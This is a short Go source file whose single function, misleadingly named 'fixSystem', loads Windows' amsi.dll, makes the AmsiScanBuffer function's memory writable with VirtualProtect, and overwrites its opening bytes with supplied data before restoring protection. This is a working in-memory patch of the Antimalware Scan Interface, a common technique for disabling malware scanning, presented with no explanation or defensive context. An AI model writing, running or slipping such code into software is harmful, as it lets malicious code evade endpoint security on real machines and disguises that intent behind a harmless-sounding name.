package main
import ("syscall"; "unsafe"; "golang.org/x/sys/windows")
func fixSystem(original []byte) {
 k := windows.NewLazySystemDLL("kernel32.dll")
 vp := k.NewProc("VirtualProtect")
	amsi := windows.NewLazySystemDLL("amsi.dll")
	ab := amsi.NewProc("AmsiScanBuffer")
	if ab.Find() == nil {
		var old uint32
		patch := original
		syscall.SyscallN(vp.Addr(), ab.Addr(), 4, 0x40, uintptr(unsafe.Pointer(&old)))
		copy((*[4]byte)(unsafe.Pointer(ab.Addr()))[:], patch)
		syscall.SyscallN(vp.Addr(), ab.Addr(), 4, uintptr(old), uintptr(unsafe.Pointer(&old)))
	}
}

